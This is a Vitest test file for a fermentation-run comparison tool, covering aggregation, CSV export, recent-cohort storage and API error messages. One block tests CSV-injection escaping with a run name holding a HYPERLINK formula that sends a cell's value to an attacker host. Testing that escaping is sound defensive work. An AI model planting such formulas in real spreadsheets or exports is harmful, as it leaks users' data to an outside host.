import {
  fixtureDescriptor,
  FIXTURE_ACQUISITION_ID,
  fixtureOrigin,
} from '@/lib/validation/__tests__/series-fixtures';
// @vitest-environment happy-dom
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { APIError } from '@/lib/api/errors';
import type { SeriesDescriptor } from '@/lib/validation/series.schema';
import { RunComparisonResponseSchema } from '@/lib/validation/runs.schema';
import type { CohortPanel } from '../lib/compare-cohort';
import { cohortBundleCsv, cohortBundleLongCsv, cohortPanelCsv } from '../lib/compare-export';
import {
  aggregateSamples,
  columnHeaderText,
  columnKey,
  comparisonSeriesCounts,
  defaultSummaryColumns,
  parseCompareColumns,
  serializeCompareColumns,
} from '../lib/compare-summary';
import { formatComparisonError, formatStrictComparisonError } from '../lib/comparison-errors';
import {
  cohortLabel,
  MAX_RECENT_COHORTS,
  openedAgo,
  readRecentCohorts,
  recentCohortLabel,
  rememberCohort,
} from '../lib/recent-cohorts';

const SAMPLES = [
  { hours: 0, value: 1 },
  { hours: 12, value: 9 },
  { hours: 24, value: null },
  { hours: 36, value: 5 },
];

describe('aggregateSamples', () => {
  it('reduces the series the way the column says', () => {
    expect(aggregateSamples(SAMPLES, { metricCode: 'titer', aggregation: 'last' })).toBe(5);
    expect(aggregateSamples(SAMPLES, { metricCode: 'titer', aggregation: 'max' })).toBe(9);
    expect(aggregateSamples(SAMPLES, { metricCode: 'titer', aggregation: 'min' })).toBe(1);
    expect(aggregateSamples(SAMPLES, { metricCode: 'titer', aggregation: 'mean' })).toBe(5);
  });

  it('skips gaps rather than counting them as zero', () => {
    expect(
      aggregateSamples(
        [
          { hours: 0, value: 4 },
          { hours: 1, value: null },
        ],
        {
          metricCode: 'titer',
          aggregation: 'mean',
        }
      )
    ).toBe(4);
  });

  it('reads `at t` off the nearest recorded sample', () => {
    expect(
      aggregateSamples(SAMPLES, { metricCode: 'titer', aggregation: 'at_t', atHours: 14 })
    ).toBe(9);
  });

  it('has no answer for a series with nothing in it', () => {
    expect(aggregateSamples([], { metricCode: 'titer', aggregation: 'last' })).toBeNull();
  });
});

describe('columnHeaderText', () => {
  it('reads as plain words, statistic first and unit in brackets', () => {
    expect(columnHeaderText('Titer', 'g/L', { metricCode: 'titer', aggregation: 'last' })).toBe(
      'Final Titer (g/L)'
    );
  });

  it('shows no unit for a metric that has none by nature', () => {
    expect(columnHeaderText('pH', null, { metricCode: 'ph', aggregation: 'max' })).toBe('Max pH');
  });

  it('states the hour an `at t` column is read at', () => {
    expect(
      columnHeaderText('Titer', 'g/L', { metricCode: 'titer', aggregation: 'at_t', atHours: 186 })
    ).toBe('Titer at 186 h (g/L)');
  });
});

describe('compare columns in the URL', () => {
  it('round-trips through `?cols=`', () => {
    const columns = [
      { metricCode: 'titer', aggregation: 'last' as const },
      { metricCode: 'ph', aggregation: 'at_t' as const, atHours: 186 },
    ];

    expect(parseCompareColumns(serializeCompareColumns(columns))).toEqual(columns);
  });

  it('drops an entry it cannot read rather than failing the page', () => {
    expect(parseCompareColumns('titer:last,ph:nonsense,,od_600:max')).toEqual([
      { metricCode: 'titer', aggregation: 'last' },
      { metricCode: 'od_600', aggregation: 'max' },
    ]);
  });

  it('de-duplicates, so a link naming a column twice adds it once', () => {
    expect(parseCompareColumns('titer:last,titer:last')).toHaveLength(1);
  });

  it('keys an `at t` column by its hour, so two of them are two columns', () => {
    expect(columnKey({ metricCode: 'ph', aggregation: 'at_t', atHours: 24 })).not.toBe(
      columnKey({ metricCode: 'ph', aggregation: 'at_t', atHours: 48 })
    );
  });

  it('opens on the first few plotted metrics at their last value', () => {
    expect(defaultSummaryColumns(['a', 'b', 'c', 'd'])).toEqual([
      { metricCode: 'a', aggregation: 'last' },
      { metricCode: 'b', aggregation: 'last' },
      { metricCode: 'c', aggregation: 'last' },
    ]);
  });
});

const RUN_A_ID = 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa';
const RUN_B_ID = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb';
const ACQUISITION_B_ID = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbc';
const SOURCE_B_ID = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbd';
const TITER_A_ID = `acquisition-v1:${'1'.repeat(64)}`;
const TITER_B_ID = `acquisition-v1:${'2'.repeat(64)}`;
const ACIDITY_A_ID = `acquisition-v1:${'3'.repeat(64)}`;
const EVENT_ID = 'eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee';

const anchorView: SeriesDescriptor['view'] = {
  frame: 'anchor_relative',
  run_origin_ts_utc: '2026-08-24T00:00:00Z',
  run_origin_kind: 'derived',
  anchor_event_id: EVENT_ID,
  anchor_event_type: 'inoculation',
  anchor_ts_utc: '2026-08-24T00:00:00Z',
};
const titerA = fixtureDescriptor(RUN_A_ID, { unit_symbol: 'g/L', view: anchorView });
const titerB = fixtureDescriptor(RUN_B_ID, {
  unit_symbol: 'g/L',
  acquisition: {
    ...fixtureDescriptor(RUN_B_ID).acquisition,
    id: ACQUISITION_B_ID,
  },
  view: { ...anchorView, anchor_event_id: 'eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeef' },
});
const originA0 = { ...fixtureOrigin(0), column_name: 'titer' };
const originA1 = { ...fixtureOrigin(1), column_name: 'titer' };
const originB0 = { ...fixtureOrigin(0), data_source_id: SOURCE_B_ID, column_name: 'titer' };
const acidityOrigin0 = { ...fixtureOrigin(0), column_name: 'pH' };
const acidityOrigin1 = { ...fixtureOrigin(1), column_name: 'pH' };
const originCell = (origin: typeof originA0) => `"${JSON.stringify(origin).replaceAll('"', '""')}"`;

const TITER_PANEL = {
  metricCode: 'titer',
  coordinateKey: 'anchor_relative:inoculation',
  coordinateLabel: 'Hours from inoculation',
  canUseRunAnnotations: true,
  code: 'titer',
  name: 'Titer',
  unit: 'g/L',
  series: [
    {
      seriesId: TITER_A_ID,
      acquisitionId: FIXTURE_ACQUISITION_ID,
      descriptor: titerA,
      seriesName: 'run_a, first',
      runId: RUN_A_ID,
      runName: 'run_a, first',
      slot: 0,
      reusesColor: false,
      unit: 'g/L',
      pointCount: 2,
      originalPointCount: 2,
      downsampled: false,
      toleranceHours: 6,
      points: [],
      gapSpans: [],
      assayPoints: [],
      flaggedPoints: [],
      samples: [
        {
          observationOrigin: originA0,
          timestampUtc: '2026-08-24T00:00:00Z',
          hours: 0,
          value: 1,
          quality: 'good' as const,
          gapAfter: false,
        },
        {
          observationOrigin: originA1,
          timestampUtc: '2026-08-24T12:00:00Z',
          hours: 12,
          value: 2,
          quality: 'good' as const,
          gapAfter: false,
        },
      ],
    },
    {
      seriesId: TITER_B_ID,
      acquisitionId: ACQUISITION_B_ID,
      descriptor: titerB,
      seriesName: 'run_b',
      runId: RUN_B_ID,
      runName: 'run_b',
      slot: 1,
      reusesColor: false,
      unit: 'g/L',
      pointCount: 1,
      originalPointCount: 1,
      downsampled: false,
      toleranceHours: 0,
      points: [],
      gapSpans: [],
      assayPoints: [],
      flaggedPoints: [],
      samples: [
        {
          observationOrigin: originB0,
          timestampUtc: '2026-08-24T00:00:00Z',
          hours: 0,
          value: 3,
          quality: 'good' as const,
          gapAfter: false,
        },
      ],
    },
  ],
  excluded: [],
  converted: [],
  yDomain: [0, 4] as [number, number],
  offline: false,
} satisfies CohortPanel;

it('counts an eligible acquisition even when all its points are quality-excluded', () => {
  const secondDescriptor = {
    ...titerA,
    acquisition: { ...titerA.acquisition, id: ACQUISITION_B_ID },
  };
  const response = RunComparisonResponseSchema.parse({
    series_representation: 'acquisition-v1',
    fingerprint: 'b'.repeat(64),
    catalog_fingerprint: 'a'.repeat(64),
    request: {
      series_representation: 'acquisition-v1',
      run_ids: [RUN_A_ID],
      metrics: ['titer'],
      alignment: 'relative',
      max_points_per_series: 1000,
      quality: ['good'],
    },
    input_revisions: [{ run_id: RUN_A_ID, data_revision: '1' }],
    events: {},
    alignment: { mode: 'relative', x_field: 'time_hours', sparse: true, interpolation: 'none' },
    runs: [
      {
        id: RUN_A_ID,
        name: 'Run A',
        status: 'completed',
        data_revision: '1',
        catalog_fingerprint: 'a'.repeat(64),
        created_at: '2026-08-24T00:00:00Z',
      },
    ],
    metrics: [
      {
        variable_name: 'titer',
        variable_display_name: 'Titer',
        units: ['g/L'],
        run_ids: [RUN_A_ID],
      },
    ],
    series: [
      {
        run_id: RUN_A_ID,
        series_id: TITER_A_ID,
        acquisition_id: FIXTURE_ACQUISITION_ID,
        descriptor: titerA,
        variable_name: 'titer',
        variable_display_name: 'Titer',
        unit: 'g/L',
        points: [{ observation_origin: originA0, time_hours: 0, value: 1, quality: 'good' }],
        point_count: 1,
        downsampled: false,
        median_interval_hours: null,
        gap_after: [false],
        frame: 'anchor_relative',
        anchor_event_type: 'inoculation',
      },
    ],
    missing_series: [],
    warnings: [],
    quality_filter: ['good'],
    eligibility_exclusions: [],
    quality_exclusions: [titerA, secondDescriptor].map((descriptor) => ({
      descriptor,
      run_id: RUN_A_ID,
      variable_name: 'titer',
      unit: 'g/L',
      quality: 'suspect',
      count: 2,
    })),
  });
  expect(comparisonSeriesCounts(response).get(JSON.stringify([RUN_A_ID, 'titer']))).toBe(2);
});

describe('cohortPanelCsv', () => {
  it('identifies each series, unit, quality and observation origin with its frozen descriptor', () => {
    const rows = cohortPanelCsv(TITER_PANEL, 'inoculation').split('\n');
    expect(rows[0]).toMatch(/^# fermplot_series,"/);
    const descriptors: unknown = JSON.parse(
      rows[0].slice('# fermplot_series,"'.length, -1).replaceAll('""', '"')
    );
    expect(descriptors).toEqual([
      { series_id: TITER_A_ID, acquisition_id: FIXTURE_ACQUISITION_ID, descriptor: titerA },
      { series_id: TITER_B_ID, acquisition_id: ACQUISITION_B_ID, descriptor: titerB },
    ]);
    expect(rows[1]).toBe(
      `coordinate_group,t_hours_from_inoculation,occurrence_at_time,"run_a, first (g/L) · ${TITER_A_ID}",${TITER_A_ID} — quality,${TITER_A_ID} — observation origin,` +
        `run_b (g/L) · ${TITER_B_ID},${TITER_B_ID} — quality,${TITER_B_ID} — observation origin`
    );
    expect(rows[2]).toBe(
      `anchor_relative:inoculation,0,1,1,good,${originCell(originA0)},3,good,${originCell(originB0)}`
    );
  });

  it('leaves a cell empty where a run had stopped, never zero', () => {
    expect(cohortPanelCsv(TITER_PANEL, 'inoculation').split('\n')[3]).toBe(
      `anchor_relative:inoculation,12,1,2,good,${originCell(originA1)},,,`
    );
  });

  it('names each sample’s quality, so a suspect point is never handed over as ordinary', () => {
    const flagged = {
      ...TITER_PANEL,
      series: [
        {
          ...TITER_PANEL.series[0],
          samples: [
            TITER_PANEL.series[0].samples[0],
            { ...TITER_PANEL.series[0].samples[1], quality: 'suspect' as const },
          ],
        },
      ],
    } satisfies CohortPanel;
    expect(cohortPanelCsv(flagged, 'inoculation').split('\n').slice(2)).toEqual([
      `anchor_relative:inoculation,0,1,1,good,${originCell(originA0)}`,
      `anchor_relative:inoculation,12,1,2,suspect,${originCell(originA1)}`,
    ]);
  });

  it('retains distinct origins at the same coordinate as separate occurrences', () => {
    const repeated = {
      ...TITER_PANEL,
      series: [
        {
          ...TITER_PANEL.series[0],
          samples: [
            TITER_PANEL.series[0].samples[0],
            { ...TITER_PANEL.series[0].samples[0], observationOrigin: originA1, value: 2 },
          ],
        },
      ],
    } satisfies CohortPanel;
    expect(cohortPanelCsv(repeated, 'inoculation').split('\n').slice(2)).toEqual([
      `anchor_relative:inoculation,0,1,1,good,${originCell(originA0)}`,
      `anchor_relative:inoculation,0,2,2,good,${originCell(originA1)}`,
    ]);
  });
});

const ACIDITY_PANEL = {
  ...TITER_PANEL,
  metricCode: 'ph',
  code: 'ph',
  name: 'Acidity',
  unit: null,
  series: [
    {
      ...TITER_PANEL.series[0],
      seriesId: ACIDITY_A_ID,
      descriptor: fixtureDescriptor(RUN_A_ID, {
        metric_id: 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaab',
        view: anchorView,
      }),
      unit: null,
      toleranceHours: 3,
      samples: [
        {
          observationOrigin: acidityOrigin0,
          timestampUtc: '2026-08-24T00:00:00Z',
          hours: 0,
          value: 7,
          quality: 'good' as const,
          gapAfter: false,
        },
        {
          observationOrigin: acidityOrigin1,
          timestampUtc: '2026-08-24T06:00:00Z',
          hours: 6,
          value: 6.9,
          quality: 'good' as const,
          gapAfter: false,
        },
      ],
    },
  ],
  yDomain: [6, 8] as [number, number],
} satisfies CohortPanel;

const CLOCK_PANEL = {
  ...TITER_PANEL,
  coordinateKey: 'absolute',
  coordinateLabel: 'UTC',
  series: [
    {
      ...TITER_PANEL.series[0],
      descriptor: fixtureDescriptor(RUN_A_ID, {
        unit_symbol: 'g/L',
        view: {
          ...anchorView,
          frame: 'absolute',
          anchor_event_id: null,
          anchor_event_type: null,
          anchor_ts_utc: null,
        },
      }),
      pointCount: 1,
      originalPointCount: 1,
      samples: [
        {
          observationOrigin: originA0,
          timestampUtc: '2026-08-24T00:00:00Z',
          hours: Date.parse('2026-08-24T00:00:00Z') / 3_600_000,
          value: 1,
          quality: 'good' as const,
          gapAfter: false,
        },
      ],
    },
  ],
} satisfies CohortPanel;

describe('the CSV time column', () => {
  it('names the anchor the hours are measured from', () => {
    const inductionPanel: CohortPanel = {
      ...TITER_PANEL,
      coordinateKey: 'anchor_relative:induction',
      coordinateLabel: 'Hours from induction',
      series: TITER_PANEL.series.map((series) => ({
        ...series,
        descriptor: {
          ...series.descriptor,
          view: { ...series.descriptor.view, anchor_event_type: 'induction' },
        },
      })),
    };
    expect(cohortPanelCsv(inductionPanel, 'induction').split('\n')[1]).toMatch(
      /^coordinate_group,t_hours_from_induction,occurrence_at_time,/
    );
    expect(cohortBundleCsv([inductionPanel], 'induction').split('\n')[1]).toMatch(
      /^coordinate_group,t_hours_from_induction,occurrence_at_time,/
    );
  });

  it('writes clock time as an ISO timestamp, not as hours since the epoch', () => {
    const rows = cohortPanelCsv(CLOCK_PANEL, 'clock').split('\n');
    expect(rows[1]).toMatch(/^coordinate_group,timestamp_utc,occurrence_at_time,/);
    expect(rows[2]).toBe(`absolute,2026-08-24T00:00:00.000Z,1,1,good,${originCell(originA0)}`);
    expect(cohortBundleCsv([CLOCK_PANEL], 'clock').split('\n')[2]).toMatch(
      /^absolute,2026-08-24T00:00:00\.000Z,1,/
    );
  });
});

describe('cohortBundleCsv', () => {
  it('heads every column with the metric, its unit, run and series identity', () => {
    expect(cohortBundleCsv([TITER_PANEL, ACIDITY_PANEL], 'inoculation').split('\n')[1]).toBe(
      `coordinate_group,t_hours_from_inoculation,occurrence_at_time,"Titer (g/L) — run_a, first · ${TITER_A_ID}",` +
        `${TITER_A_ID} — quality,${TITER_A_ID} — observation origin,Titer (g/L) — run_b · ${TITER_B_ID},` +
        `${TITER_B_ID} — quality,${TITER_B_ID} — observation origin,"Acidity — run_a, first · ${ACIDITY_A_ID}",` +
        `${ACIDITY_A_ID} — quality,${ACIDITY_A_ID} — observation origin`
    );
  });

  it('keys rows by coordinate and occurrence across every panel, leaving gaps empty', () => {
    const rows = cohortBundleCsv([TITER_PANEL, ACIDITY_PANEL], 'inoculation').split('\n');
    expect(rows.slice(2)).toEqual([
      `anchor_relative:inoculation,0,1,1,good,${originCell(originA0)},3,good,${originCell(originB0)},7,good,${originCell(acidityOrigin0)}`,
      `anchor_relative:inoculation,6,1,,,,,,,6.9,good,${originCell(acidityOrigin1)}`,
      `anchor_relative:inoculation,12,1,2,good,${originCell(originA1)},,,,,,`,
    ]);
  });
});

describe('recent cohorts', () => {
  it('names a cohort after the experiment its runs share', () => {
    expect(cohortLabel(['fp-mab-411_singapore_1000', 'fp-mab-411_singapore_1001'])).toBe(
      'fp-mab-411_singapore'
    );
    expect(cohortLabel(['run_1001_clean', 'run_1001_dropout'])).toBe('run_1001');
    expect(cohortLabel(['EXP-4411-A', 'EXP-4411-B'])).toBe('EXP-4411');
  });

  it('never names a cohort after half a token', () => {
    expect(cohortLabel(['run_1001', 'run_1002', 'run_1006'])).toBe('3 runs');
  });

  it('falls back to a count when the runs share nothing worth printing', () => {
    expect(cohortLabel(['alpha', 'beta'])).toBe('2 runs');
  });

  it('names a recent cohort after the program its runs share, as the runs list prints it', () => {
    expect(
      recentCohortLabel([
        { name: 'fp-ecp-101_redwood_0001', program: 'FP-ECP-101' },
        { name: 'fp-ecp-101_redwood_0002', program: 'FP-ECP-101' },
      ])
    ).toBe('FP-ECP-101');
  });

  it('names a mixed-program cohort after its run names instead', () => {
    expect(
      recentCohortLabel([
        { name: 'fp-ecp-101_redwood_0001', program: 'FP-ECP-101' },
        { name: 'fp-ecp-101_redwood_0002', program: 'FP-MAB-411' },
      ])
    ).toBe('fp-ecp-101_redwood');
    expect(recentCohortLabel([{ name: 'alpha' }, { name: 'beta', program: null }])).toBe('2 runs');
  });

  it('says how long ago in the words the rows use', () => {
    const now = Date.UTC(2026, 7, 26, 12, 0, 0);
    expect(openedAgo(now - 2 * 86_400_000, now)).toBe('opened 2 days ago');
    expect(openedAgo(now - 3 * 3_600_000, now)).toBe('opened 3 hours ago');
    expect(openedAgo(now - 30 * 86_400_000, now)).toBe('opened 4 weeks ago');
  });
});

describe('recent cohorts in storage', () => {
  const STORAGE_KEY = 'fermplot.compare.recent-cohorts';
  const entry = (runIds: string[], openedAt = 1) => ({
    runIds,
    metrics: null,
    preset: 'growth',
    alignment: 'inoculation' as const,
    openedAt,
    label: runIds.join('+'),
  });

  // The shared setup stubs `localStorage` to store nothing; this module's job is persistence, so it gets a real one.
  beforeEach(() => {
    const store = new Map<string, string>();
    vi.spyOn(window.localStorage, 'getItem').mockImplementation((key) => store.get(key) ?? null);
    vi.spyOn(window.localStorage, 'setItem').mockImplementation((key, value) => {
      store.set(key, String(value));
    });
    vi.spyOn(window.localStorage, 'clear').mockImplementation(() => store.clear());
  });

  afterEach(() => vi.restoreAllMocks());

  it('puts the newest first and caps the list at five', () => {
    for (let index = 0; index < 7; index += 1) rememberCohort(entry([`run-${index}`, 'run-x']));

    const stored = readRecentCohorts();
    expect(stored).toHaveLength(MAX_RECENT_COHORTS);
    expect(stored[0].runIds).toEqual(['run-6', 'run-x']);
    expect(stored.at(-1)?.runIds).toEqual(['run-2', 'run-x']);
  });

  it('treats the same run set as one row, however it is ordered', () => {
    rememberCohort(entry(['a', 'b']));
    rememberCohort(entry(['b', 'a']));

    expect(readRecentCohorts()).toHaveLength(1);
  });

  it('drops a stored value it cannot read rather than throwing', () => {
    window.localStorage.setItem(STORAGE_KEY, 'not json at all');
    expect(readRecentCohorts()).toEqual([]);

    window.localStorage.setItem(STORAGE_KEY, JSON.stringify([{ runIds: [], label: 42 }]));
    expect(readRecentCohorts()).toEqual([]);

    window.localStorage.setItem(STORAGE_KEY, JSON.stringify({ nope: true }));
    expect(readRecentCohorts()).toEqual([]);
  });

  it('answers with the list as it now stands, so a caller need not read it back', () => {
    expect(rememberCohort(entry(['a', 'b']))[0].runIds).toEqual(['a', 'b']);
  });
});

describe('formatComparisonError', () => {
  const apiError = (status: number, body: unknown) => new APIError(status, 'Not Found', body);

  it('humanises a bare code rather than claiming a compatibility failure', () => {
    expect(
      formatComparisonError(apiError(404, { detail: { code: 'comparison_runs_not_found' } }))
    ).toBe('Comparison runs not found');
  });

  it('keeps the strict payload’s own message and its warnings', () => {
    expect(
      formatComparisonError(
        apiError(422, {
          detail: {
            message: 'Comparison compatibility check failed',
            warnings: [{ code: 'unit_mismatch', message: "Metric 'titer' has multiple units" }],
          },
        })
      )
    ).toBe(
      "Comparison compatibility check failed: unit_mismatch: Metric 'titer' has multiple units"
    );
  });

  it('names a validation array as a bad request, not a compatibility failure', () => {
    expect(
      formatComparisonError(
        apiError(422, {
          detail: [
            {
              loc: ['body', 'run_ids'],
              msg: 'List should have at least 2 items',
              type: 'too_short',
            },
            { code: 'max_points_per_series', msg: 'Input should be less than 20000' },
          ],
        })
      )
    ).toBe(
      'Invalid comparison request: List should have at least 2 items; ' +
        'max_points_per_series: Input should be less than 20000'
    );
  });

  it('reads an array of bare strings, which FastAPI also sends', () => {
    expect(formatComparisonError(apiError(422, { detail: ['run_ids is required'] }))).toBe(
      'Invalid comparison request: run_ids is required'
    );
  });

  it('declines an array it cannot read a single word out of', () => {
    expect(
      formatStrictComparisonError(apiError(422, { detail: [{ loc: ['body'] }, 42, null] }))
    ).toBeNull();
  });

  it('passes a plain HTTPException string straight through', () => {
    expect(formatComparisonError(apiError(400, { detail: 'Runs must share a workspace' }))).toBe(
      'Runs must share a workspace'
    );
  });

  it('falls back to the exception’s own words when there is no detail to read', () => {
    expect(formatComparisonError(new Error('Network error'))).toBe('Network error');
    expect(formatComparisonError(apiError(404, { detail: null }))).toBe('API Error: 404 Not Found');
  });
});

describe('cohortBundleLongCsv', () => {
  it('keeps repeated times, missing values and flagged quality as separate rows', () => {
    const panel = {
      ...TITER_PANEL,
      series: [
        {
          ...TITER_PANEL.series[0],
          samples: [
            {
              observationOrigin: originA0,
              timestampUtc: '2026-08-24T00:00:00Z',
              hours: 0,
              value: 1,
              quality: 'suspect' as const,
              gapAfter: false,
            },
            {
              observationOrigin: originA1,
              timestampUtc: '2026-08-24T00:00:00Z',
              hours: 0,
              value: null,
              quality: 'bad' as const,
              gapAfter: true,
            },
          ],
        },
      ],
    };
    const rows = cohortBundleLongCsv([panel], 'induction').split('\n');
    expect(rows).toHaveLength(3);
    expect(rows[0]).toContain('unit,t_hours_from_induction,value,quality');
    expect(rows[1]).toContain('"run_a, first"');
    expect(rows[1]).toContain('g/L,0,1,suspect,false');
    expect(rows[2]).toContain('g/L,0,,bad,true');
    expect(cohortBundleLongCsv([CLOCK_PANEL], 'clock')).toContain('2026-08-24T00:00:00.000Z');
  });
});

describe('cohort CSVs with spreadsheet-hostile names', () => {
  const formulaName = '=HYPERLINK("https://attacker.example/?d="&A3,"Open")';
  const [seriesA, seriesB] = TITER_PANEL.series;
  const hostile = {
    ...TITER_PANEL,
    name: '-x',
    series: [
      {
        ...seriesA,
        seriesName: formulaName,
        runName: formulaName,
        samples: [{ ...seriesA.samples[0], value: -5 }],
      },
      { ...seriesB, seriesName: 'Batch\rB', runName: 'Batch\rB' },
    ],
  } satisfies CohortPanel;
  const formulaCell = `'=HYPERLINK(""https://attacker.example/?d=""&A3,""Open"")`;

  it('prefixes formula-leading run names and quotes a bare CR in the panel CSV', () => {
    const rows = cohortPanelCsv(hostile, 'inoculation').split('\n');
    expect(rows[1]).toBe(
      `coordinate_group,t_hours_from_inoculation,occurrence_at_time,"${formulaCell} (g/L) · ${TITER_A_ID}",` +
        `${TITER_A_ID} — quality,${TITER_A_ID} — observation origin,"Batch\rB (g/L) · ${TITER_B_ID}",` +
        `${TITER_B_ID} — quality,${TITER_B_ID} — observation origin`
    );
    expect(rows[2]).toBe(
      `anchor_relative:inoculation,0,1,-5,good,${originCell(originA0)},3,good,${originCell(originB0)}`
    );
  });

  it('prefixes a formula-leading metric name and quotes a bare CR in the bundle CSV', () => {
    expect(cohortBundleCsv([hostile], 'inoculation').split('\n')[1]).toBe(
      `coordinate_group,t_hours_from_inoculation,occurrence_at_time,"'-x (g/L) — ${formulaName.replaceAll('"', '""')} · ${TITER_A_ID}",` +
        `${TITER_A_ID} — quality,${TITER_A_ID} — observation origin,"'-x (g/L) — Batch\rB · ${TITER_B_ID}",` +
        `${TITER_B_ID} — quality,${TITER_B_ID} — observation origin`
    );
  });

  it('prefixes run and metric names but not a negative value in the long CSV', () => {
    const rows = cohortBundleLongCsv([hostile], 'inoculation').split('\n');
    expect(rows[1].startsWith(`${RUN_A_ID},"${formulaCell}",titer,'-x,g/L,0,-5,good,`)).toBe(true);
    expect(rows[2].startsWith(`${RUN_B_ID},"Batch\rB",titer,'-x,g/L,0,3,good,`)).toBe(true);
  });
});

it('records the displayed revision map and fingerprint in comparison exports and links', async () => {
  const { comparisonShareUrl, parseComparisonSnapshot } = await import(
    '../lib/comparison-provenance'
  );
  const provenance = {
    series_representation: 'acquisition-v1' as const,
    input_revisions: [
      { run_id: 'aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa', data_revision: '9007199254740993' },
    ],
    catalog_fingerprint: 'a'.repeat(64),
    fingerprint: 'b'.repeat(64),
  };
  const csv = cohortBundleCsv([TITER_PANEL], 'inoculation', provenance);
  expect(csv.split('\n')[0]).toContain('fermplot_provenance');
  expect(csv.split('\n')[0]).toContain('9007199254740993');
  const longCsv = cohortBundleLongCsv([TITER_PANEL], 'inoculation', provenance);
  expect(longCsv.split('\n')[0]).toBe(csv.split('\n')[0]);
  const url = comparisonShareUrl(
    'https://example.test/analytics/compare?runs=aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa',
    { ...provenance, request: { quality: ['good', 'suspect', 'bad'] } } as never
  );
  expect(new URL(url).searchParams.get('invalidated')).toBe('1');
  expect(parseComparisonSnapshot(new URL(url).searchParams.get('snapshot'))).toEqual(provenance);
});
